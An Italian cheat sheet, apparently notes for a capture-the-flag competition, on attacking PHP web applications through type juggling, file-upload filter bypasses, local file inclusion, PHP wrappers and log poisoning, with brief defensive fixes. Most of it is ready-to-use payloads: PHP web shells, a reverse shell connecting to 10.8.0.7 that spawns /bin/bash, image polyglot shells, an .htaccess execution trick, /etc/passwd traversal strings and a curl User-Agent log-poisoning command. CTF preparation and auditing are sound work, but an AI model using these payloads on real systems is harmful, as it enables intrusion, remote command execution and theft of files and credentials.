---
tags:
  - web-security
  - php
  - type-juggling
  - file-upload
  - lfi
  - path-traversal
---

# 🐘 Web – PHP, File Upload, LFI & Type Juggling

← Torna a [[00_INDEX_GARA]]

> [!info] Quando aprire questo file
> Quando hai davanti un **file `.php`**, un **form di upload**, un parametro tipo **`?page=` / `?file=`**, confronti deboli **`==`**, **`strcmp()`**, **`in_array()`**, **`extract()`**, **`preg_match()`**, **`intval()`** o errori di **Path Traversal**.

**Mappa rapida:** [[#1. PHP Type Juggling (`==` vs `===`)]] · [[#2. File Upload & Bypass dei Filtri]] · [[#3. LFI (Local File Inclusion), Path Traversal & PHP Wrappers]] · [[#4. Verifica nel Codice Sorgente (Audit Difensivo)]]

| Cosa vedi nel `.php` o nel sito | Salta subito a |
| :--- | :--- |
| **`==`, `md5()`, `sha1()`, `strcmp()`, `in_array()`, `extract()`, `intval()`, `preg_match()`** | [[#1. PHP Type Juggling (`==` vs `===`)]] |
| **Form di caricamento file / immagini (`/uploads/`, `Content-Type`, `getimagesize`)** | [[#2. File Upload & Bypass dei Filtri]] |
| **Parametri `?page=`, `?file=`, `include()`, `require()`, `file_get_contents()`** | [[#3. LFI (Local File Inclusion), Path Traversal & PHP Wrappers]] |
| **Audit difensivo / path handling in Python o PHP (`realpath`, `os.path.join`)** | [[#4. Verifica nel Codice Sorgente (Audit Difensivo)]] |

---

## 1. PHP Type Juggling (`==` vs `===`)

### Segnali nel sorgente PHP
- `==`, `!=` o `switch ($var)` su password, hash, token o ruoli.
- `in_array($x, $list)` o `array_search($x, $list)` senza terzo parametro `true`.
- `strcmp($a, $b)` o `md5($input)` su parametri non verificati con `is_string()`.
- `extract($_GET)` / `parse_str($str)` senza flag `EXTR_SKIP`: permette di sovrascrivere variabili PHP già definite (es. `?is_admin=1`).
- `preg_match('/^[a-z]+$/', $x)` senza modificatore `D`: un newline `%0a` alla fine della stringa bypassa `$` (`abc%0a<payload>`).
- **`intval("123asd") == 123`:** `intval()` in PHP si ferma al primo carattere non numerico senza errori — un valore che inizia con un ID valido (`1...`) può superare controlli `in_array(intval($id), [1,2,3])` e poi finire in una query SQL o path.

### Tabella Payload Pronti

| Situazione | Perché funziona | Payload da provare |
| :--- | :--- | :--- |
| **`md5($a) == md5($b)`** | Entrambi iniziano per `0e` + sole cifre → valutati `0 == 0` | `QNKCDZO` e `240610708` (anche `s878926199a`, `s155964671a`) |
| **`sha1($a) == sha1($b)`** | Entrambi hash `0e` + sole cifre | `aaroZmOk` e `aaK1STfY` |
| **`$x == md5($x)`** | Input e proprio hash sono entrambi `0e...` numerici | `0e215962017` |
| **Array injection (`?p[]=1`)** | `md5(array)` / `strcmp(array, str)` → `NULL` → `NULL == 0/false` *(PHP < 8)* | `?param[]=1` |
| **JSON Type Juggling** | `json_decode` preserva `bool`/`int`; `true == "qualunque_str"` è `true`! | `{"password": true}` oppure `{"password": 0}` |
| **Stringa ↔ Intero *(PHP < 8)*** | `"admin" == 0` e `"0e123abc" == 0` → `true` | `0` o `"0"` (su PHP 8 resta `true` `"0" == 0`) |

### Script Python per trovare un hash `0e...` custom (es. con prefisso o slice)
```python
import hashlib

i = 0
while True:
    cand = f"0e{i}".encode()
    h = hashlib.md5(cand).hexdigest()[:24]  # adatta lo slice se il server tronca l'hash
    if h.startswith("0e") and h[2:].isdigit():
        print(f"Payload: {cand.decode()} -> Hash: {h}")
        break
    i += 1
```

### Come correggerlo in Code Review
- Usare sempre `===` / `!==` e `in_array($x, $arr, true)`.
- Verificare `is_string($input)` prima di `md5`/`hash`/`strcmp`.
- Per segreti/HMAC usare `hash_equals($expected, $actual)` (timing-safe).

---

## 2. File Upload & Bypass dei Filtri

### Flusso rapido di test
1. **Carica un'immagine valida** (`.jpg`/`.png`) e osserva nella risposta HTTP o nel DOM il percorso in cui finisce (es. `/uploads/nomefile.jpg`).
2. **Intercetta con Burp Suite** per aggirare eventuali validazioni JavaScript lato client e testa un file minimo:
   ```php
   <?php phpinfo(); ?>
   ```
3. **Snippet PHP utili dopo l'upload** (esplorazione o shell parametrica):
   ```php
   <?php
   var_dump(scandir('/'));
   echo file_get_contents('/flag.txt');
   ?>
   ```
   ```php
   <?php system($_GET['cmd']); ?>
   ```
   Se `system()` muore subito o serve shell interattiva persistente con `nc -lvnp 9999`:
   ```php
   <?php
   $s = fsockopen("10.8.0.7", 9999);
   proc_open("/bin/bash", [$s, $s, $s], $p);
   ?>
   ```

### Tecniche di Bypass (Checklist)
- **Estensioni PHP alternative:** `.php5`, `.php7`, `.phtml`, `.phar`, `.pht`, `.inc`, oppure case misto `.pHp` / `.PHP`.
- **Doppia estensione / caratteri extra:** `shell.php.jpg`, `shell.jpg.php`, `shell.php%00.jpg`, `shell.php `, `shell.php.`.
- **Spoofing `Content-Type` (MIME):** in Burp cambia l'header della parte multipart da `application/x-php` a `image/png` o `image/jpeg`.
- **Magic Bytes / Polyglot (`getimagesize()` / `exif_imagetype()`):**
  - Prefissa il file con header GIF valido:
    ```php
    GIF89a;
    <?php system($_GET['cmd']); ?>
    ```
  - Oppure inserisci PHP nei metadati EXIF di un JPEG valido:
    ```bash
    exiftool -Comment='<?php system($_GET["cmd"]); ?>' img.jpg -o shell.php
    ```
- **Upload `.htaccess` (su Apache):** se puoi caricare `.htaccess` nella cartella upload, fai eseguire i `.jpg` come PHP:
  ```apache
  AddType application/x-httpd-php .jpg
  ```
- **Path Traversal sul `filename`:** in Burp prova `filename="../shell.php"` se `/uploads/` ha l'esecuzione PHP disabilitata.

---

## 3. LFI (Local File Inclusion), Path Traversal & PHP Wrappers

### Test base Path Traversal
- `?page=../../../../etc/passwd`
- `?page=file:///etc/passwd`
- Bypass rimozione non ricorsiva di `../`: `....//....//....//etc/passwd` o URL-encoded `..%2F..%2F..%2Fetc%2Fpasswd`.

### PHP Wrappers (leggere sorgenti senza eseguirli!)
- **Leggere codice sorgente PHP in Base64** (rivela credenziali in `config.php`, logica in `index.php`; ometti `.php` se il codice fa già `include($page . '.php')`):
  ```text
  ?page=php://filter/read=convert.base64-encode/resource=config.php
  ?page=php://filter/convert.base64-encode/resource=index
  ```
- **Esecuzione diretta tramite wrapper** (se `allow_url_include=On`):
  - `data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=` (decodifica: `<?php system($_GET['cmd']);?>`)
  - `php://input` inviando `<?php system('id'); ?>` nel body della richiesta `POST`.

### Da LFI a Esecuzione Comandi (Log & Session Poisoning)
Se non hai un form di upload ma puoi includere file locali via LFI:
1. **Access Log Poisoning:** verifica se riesci a leggere `/var/log/apache2/access.log` o `/var/log/nginx/access.log` (o `/var/log/auth.log` via username SSH).
2. Invia una richiesta HTTP con payload PHP nello `User-Agent`:
   ```bash
   curl -A "<?php system(\$_GET['cmd']); ?>" http://target/
   ```
3. Includi il log via LFI passando il comando:
   ```text
   ?page=/var/log/apache2/access.log&cmd=id
   ```
- **Altre sorgenti includibili:** `/var/lib/php/sessions/sess_<PHPSESSID>`, `/proc/self/environ`, `/proc/self/fd/<num>`.

---

## 4. Verifica nel Codice Sorgente (Audit Difensivo)

- **Python (`os.path.join` trap):** `os.path.join("/app/uploads", "/etc/passwd")` scarta `/app/uploads` se il secondo argomento inizia con `/`!
- **Canonicalizzazione corretta:**
  - **Python:** `candidate = (BASE_DIR / name).resolve()` poi verifica `candidate.is_relative_to(BASE_DIR)` (mai usare `startswith` senza separatore finale!).
  - **PHP:** `$target = realpath($baseDir . DIRECTORY_SEPARATOR . basename($file));` + `str_starts_with($target, $baseDir . DIRECTORY_SEPARATOR)`.
- **Upload sicuro:** rinominare sempre i file server-side (`uuid4`), validare whitelist estensioni + parser reale (`Image.open().verify()`), salvare fuori dalla document root.
